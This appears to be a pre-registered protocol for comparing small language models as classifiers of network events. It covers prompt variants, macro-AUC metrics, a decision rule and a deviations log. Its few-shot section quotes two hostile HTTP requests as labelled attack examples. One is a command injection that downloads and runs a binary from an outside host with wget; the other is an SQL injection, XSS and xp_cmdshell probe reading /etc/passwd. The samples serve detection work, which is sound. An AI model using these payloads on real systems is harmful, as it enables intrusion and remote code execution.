# Pre-registered protocol: prompt-fair model comparison ("fairness round")

Status: **written before any run** (2026-09-23, after the bake-off in BAKEOFF.md). Do not edit the primary metric,
decision rule or eval set after results exist; append deviations at the bottom with a timestamp.

## Motivation

The bake-off favoured Qwen3.5-4B for reasons unrelated to judgment (BAKEOFF.md, Threats 1-4): the prompt format was
tuned on Qwen and the silver set is dominated by one rule. Non-Qwen models showed one-sided answer skews. This round
gives every model the same menu of prompt formats and scores per skill, so a model is compared at its best.

## Hypotheses

- H1: at least one non-Qwen model, under its best prompt variant, reaches a macro-AUC higher than Qwen3.5-4B's best by
  more than 0.01 with a paired bootstrap 95% CI excluding 0.
- H0 (expected from the bake-off): no model beats Qwen3.5-4B under this rule.

## Models (all 4-bit, served by `qclassd.py` on all three Macs, swapped with `POST /load`)

1. `mlx-community/Qwen3.5-4B-4bit` (reference)
2. `mlx-community/Llama-3.1-8B-Instruct-4bit`
3. Foundation-Sec-8B-Instruct, converted locally: `~/models/foundation-sec-8b-instruct-4bit` (INFRA.md)
4. `mlx-community/gemma-3-4b-it-qat-4bit`

Excluded: Granite-4.0-H-Tiny (AUC 0.628 plain / 0.513 debiased), Qwen 8-bit/9B (no gain over 4B), Gemma-12B (3.3/s;
Gemma-4B represents the family).

## Prompt variants (6 per model, 24 runs)

System line and question are unchanged from production (PIPELINE.md §4). Variants differ only in the answer menu and
the presence of examples:

| id | menu | score |
|---|---|---|
| D | `Reply 1 for yes or 0 for no.` (production) | P(1)/(P(1)+P(0)) |
| W | `Reply yes or no.` | P(first token of "yes")/(P(yes)+P(no)) |
| AB | options A=malicious/B=benign and swapped (current `--debias`) | mean P(malicious) over both orders |
| D+F, W+F, AB+F | same menu, preceded by K = 4 worked examples as prior user/assistant turns in the cached prefix | as above |

Few-shot examples: 2 attack, 2 benign; chosen **before the run** from signatures of the v2 dataset that are (a) not in
the eval set (silver ∪ hard, `bakeoff.eval_set()`), and (b) do not match any silver regex. The four example texts and
their answers are to be recorded verbatim in this file (section "Few-shot examples") before the first run. The same
four examples are used for every model and menu (answer token rendered in that menu's format; for AB, in each order).
Examples live in the shared prefix, so their cost is paid once per question, not per event.

Coverage check: a run whose mean coverage is < 0.8 is reported but marked invalid (answer tokens not where expected).

## Eval set

The 782 silver rows of `bakeoff.eval_set()` (seed 1, CAP 300, v2 `signatures.csv`), unchanged. Hard set not scored
(no labels); watch list reported as secondary, with its known bias.

For per-rule scoring, rules with fewer than 10 rows are pooled: **attack-other** = zeek detection (2) + nmap probe
(6) + beacon (1) + exe (1) = 10 rows. Resulting rule groups: attack-UA (300), attack-other (10), benign-OS-update (300),
benign-vendor-DNS/TLS (108), benign-mDNS (64).

## Metrics

- **Primary: macro-AUC** = mean of five rule-group AUCs. For an attack group: AUC(group rows vs all 472 benign rows).
  For a benign group: AUC(all 310 attack rows vs group rows). Ties count 0.5.
- Uncertainty: paired bootstrap over silver rows (1,000 resamples, stratified by rule group, seed 1) of
  macro-AUC(challenger best) − macro-AUC(Qwen best).
- Secondary: pooled AUC (as in the bake-off); per-group AUC; precision and recall at the threshold where that run's
  recall ≥ 0.95 (each run gets its own threshold, removing calibration differences); sig/s (3-GPU); mean coverage;
  watch-list means.

## Decision rule

- Best variant per model = highest macro-AUC among its valid variants (the same optimistic selection is applied to
  Qwen, so the comparison is symmetric; the selection bias is acknowledged).
- A challenger **beats Qwen** iff its best macro-AUC − Qwen's best macro-AUC > 0.01 **and** the paired bootstrap 95%
  CI of that difference excludes 0.
- Speed is not part of "beats"; it decides adoption: a winner slower than 1/3 of Qwen's best-variant speed is reported
  as better but not adopted for whole-day runs without further discussion.

## What each outcome changes

| outcome | action |
|---|---|
| a challenger beats Qwen | full-day v3 run with that model + variant (needs the cache change below); compare with v2 on findings and time |
| no challenger wins, Qwen's best variant ≠ D | switch production prompt to that variant; rerun the day with a fresh cache |
| no challenger wins, Qwen's best = D | keep production as is; next experiment: source history in the prompt |
| all variants of a model invalid (coverage) | report as "format incompatible", not as worse judgment |

## Required code changes before running (not yet implemented)

- `qclassd.py`: support menu W and an optional list of example turns in the prefix (part of the prefix cache key).
- `bakeoff.py`: `--variant D|W|AB`, `--fewshot <file>`, `--silver-only`; report per-group AUC, macro-AUC, bootstrap CI,
  own-threshold P/R.
- Verdict cache key must include the prompt variant (today `verdicts/<model>/` only), e.g. `verdicts/<model>/<variant>/`.

## Known limitations of this protocol

- Silver rows are easy, rule-labelled cases; this round cannot show which model is better on ambiguous events.
- Best-variant selection on the evaluation data is optimistic for every model.
- attack-other has 10 rows; its AUC is coarse (steps of 1/10 on the positive side).
- No human labels; the watch list remains Qwen-derived.

## Phase 2: three newer models (added 2026-09-23, before any phase-1 result)

No training in either phase: only prompt format, few-shot examples and debiasing are optimised. Phase 2 runs after
phase 1 with the **identical** protocol (same 6 variants, eval set, few-shot examples, metrics, decision rule), so
its results compare directly with phase 1.

| model | released | why | preparation |
|---|---|---|---|
| `h3rb3rn/moe-expert-security-4b` | 2026-09-12 | LoRA security fine-tune of Qwen3.5-4B (the phase-1 reference): isolates the effect of security fine-tuning on the same base. 3,170 training pairs, code-vulnerability focus. | GGUF only: dequantize the Q8_0 file to bf16, then `mlx_lm.convert -q --q-bits 4` on each Mac |
| `mlx-community/gemma-4-26B-A4B-it-OptiQ-4bit-REAP-14B` | 2026-08-28 | newer generation than Gemma 3; MoE with ~4B active (speed); ~10 GB core weights fit one Mac | check the OptiQ build loads in `qclassd` (extra `optiq/` mtp/vision files) |
| `mlx-community/MiMo-V2.6-Distill-Qwen-9B-OptiQ-4bit` | 2026-09-21 | reasoning distilled into a Qwen3.5-9B; tests whether distillation helps with thinking off | same OptiQ load check |

Extra hypothesis for phase 2:
- H2: `moe-expert-security-4b` beats base Qwen3.5-4B (same variant menu) by the phase-1 decision rule. Expected: no
  (small, code-focused training set).

Considered and not included: Qwen3.6-35B-A3B REAP-19B (~12-15 GB, at the edge of the 12.7 GB Metal working set),
Titus-CybersecurityLLM (19.5 GB, Turkish-first), Lily-Cybersecurity-7B (Mistral 7B base from Dec 2023, not updated),
BaronLLM v1 (gated GGUF) / v2 (Qwen3-14B GGUF, offensive focus), Llama-3.1-8B "Security-Analyst" (weight edit, no
training data), abliterated/"uncensored" security models (safety removed; offensive focus), models > 16 GB.

## Few-shot examples

Frozen 2026-09-23, before any fairness run. File: `fewshot-inv5.json`. Selection: HTTP signatures of the v2 dataset
that are not in `bakeoff.eval_set()` (silver ∪ hard) and match no silver regex (the hard set already holds every
non-HTTP signature, so only HTTP rows were eligible). Labels judged from the event content alone, independent of the
source host's unresolved role; 10.0.31.17 and the ambiguous ip-api.com lookups were avoided on purpose. Two attack
classes (command-injection payload download, SQLi/XSS probe) and two benign classes (package download, certificate
revocation check), from four different hosts. Fixed order: attack, benign, attack, benign.

1. **attack**
   ```
   HTTP 10.194.61.117:57658 -> 10.100.101.175:80 GET 10.100.101.175/admin/api/debug/exec?cmd=wget+-q+--no-check-certificate+-O+./imix+https://10.213.37.35/AUsrbbMf/imix-primary-ppsd-linux+&&+chmod++x+./imix+&&+./imix+install+&&+rm+./imix+&&+ps+aux|grep+imix status_code=200 user_agent=curl/8.17.0 request_body_len=0
   ```
2. **benign**
   ```
   HTTP 10.100.105.2:55500 -> 151.101.66.132:80 GET dl-cdn.alpinelinux.org/alpine/v3.22/main/x86_64/libmd-1.1.0-r0.apk status_code=200 user_agent=libfetch/2.0 request_body_len=0
   ```
3. **attack**
   ```
   HTTP 10.199.4.192:39790 -> 10.100.107.103:80 POST 10.100.107.103/contact/send.php?IIkz=9896+AND+1=1+UNION+ALL+SELECT+1,NULL,'<script>alert("XSS")</script>',table_name+FROM+information_schema.tables+WHERE+2>1--/**/;+EXEC+xp_cmdshell('cat+../../../etc/passwd')# status_code=302 user_agent=Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0 request_body_len=56
   ```
4. **benign**
   ```
   HTTP 10.100.119.60:51757 -> 23.221.103.220:80 GET ocsp.digicert.com/MFEwTzBNMEswSTAJBgUrDgMCGgUABBSRXerF0eFeSWRripTgTkcJWMm7iQQUaDfg67Y7+F8Rhvv+YXsIiGX0TkICEAWXe5JEANBEVAGCrRf0k2o= status_code=200 user_agent=Microsoft-CryptoAPI/10.0 request_body_len=0
   ```

Answer tokens per menu: D `1`/`0`; W `yes`/`no`; AB the letter of `malicious`/`benign` in that order.

## Deviations

- 2026-09-23, before any run: the per-variant verdict cache (`verdicts/<model>/<variant>/`) is **not** implemented yet.
  The fairness round runs through `bakeoff.py`, which never reads or writes the verdict cache, so it is unaffected; the
  change is only needed if a non-D variant is adopted for whole-day runs, and will be made then.
- Implemented: `qclassd.py` request fields `menu` ("D"/"W") and `examples` (few-shot turns, part of the prefix-cache
  key); `bakeoff.py run --variant D|W|AB --fewshot --silver-only` and `bakeoff.py fair` (the metrics above). The fair
  report was checked on synthetic runs (perfect = 1.0, random ≈ 0.5, one inverted group = 0 for that group, low
  coverage marked invalid). All six variants were smoke-tested on Qwen3.5-2B (coverage 0.90-1.05).
- 2026-09-23 23:35, before any phase-2 run: `h3rb3rn/moe-expert-security-4b` is **on hold**. It is published only as
  GGUF (Q4_K_M, Q8_0); MLX cannot load GGUF, `transformers` 5.17.0 cannot read GGUF for the `qwen35` architecture
  (its GGUF mapping stops at qwen3/qwen3_moe), and the author has no safetensors or adapter release. Options: ask the
  author for safetensors/LoRA weights, or write and verify a qwen35 GGUF->HF converter (verify by round-tripping the
  base Qwen3.5-4B GGUF against the official weights first). Phase 2 proceeds with Gemma-4-26B-A4B REAP-14B and
  MiMo-V2.6-Distill-Qwen-9B; H2 is untested until then.
- 2026-09-23 23:50, before any phase-2 run, **supersedes the "on hold" entry above**: `moe-expert-security-4b` is
  tested in GGUF form without conversion. New `qclassd_gguf.py` serves the same `/classify` + `/load` API from
  llama.cpp (`llama-server` 0.4.1, build 10964, Homebrew), building the prompt text exactly like `qclassd.py` (same
  system line, menus, example turns; chat template of `mlx-community/Qwen3.5-4B-4bit`) and reading the answer from the
  top-50 next-token probabilities (exact token text; tokens outside the top 50 count as 0, which lowers coverage).
  To keep H2 a controlled comparison, a **control** is added: base `unsloth/Qwen3.5-4B-GGUF` Q8_0 (rev e87f176)
  vs `h3rb3rn/moe-expert-security-4b` Q8_0 (rev 6101e4e): same runtime, same (deterministic) Q8_0 quantization, so
  only the fine-tune differs. **H2 is decided on this pair** (`bakeoff.py fair --ref qwen3.5-4b-q8_0`), not against
  the MLX 4-bit Qwen. The pair also shows how much runtime + quantization alone move the score (GGUF Q8_0 base vs MLX
  4-bit base). Smoke test on mac1 (2 probe events, all 6 variants, both models): coverage 0.92-1.0 except base W on a
  benign probe (0.65); ~0.35-0.6 s/event plain, ~1.5 s/event with few-shot (llama.cpp does not reuse the example
  prefix for this hybrid architecture). Order: phase 2a Gemma-4 + MiMo (MLX), then 2b the GGUF pair.
- 2026-09-24 00:05: orchestration moved entirely onto mac1 (`overnight.sh` in screen). `qclassd.py` now serves a
  `*.gguf` model by handing off to llama.cpp through `qclassd_gguf.py` on `POST /load`, so every model switch (MLX and
  GGUF) is an HTTP call over Thunderbolt; no MacBook or SSH needed. Tested MLX -> GGUF -> MLX on mac2 from mac1. The
  Gemma-12B debiased bake-off run was interrupted to deploy this and is re-run from scratch at the end of
  `overnight.sh`. Execution order and protocol unchanged.
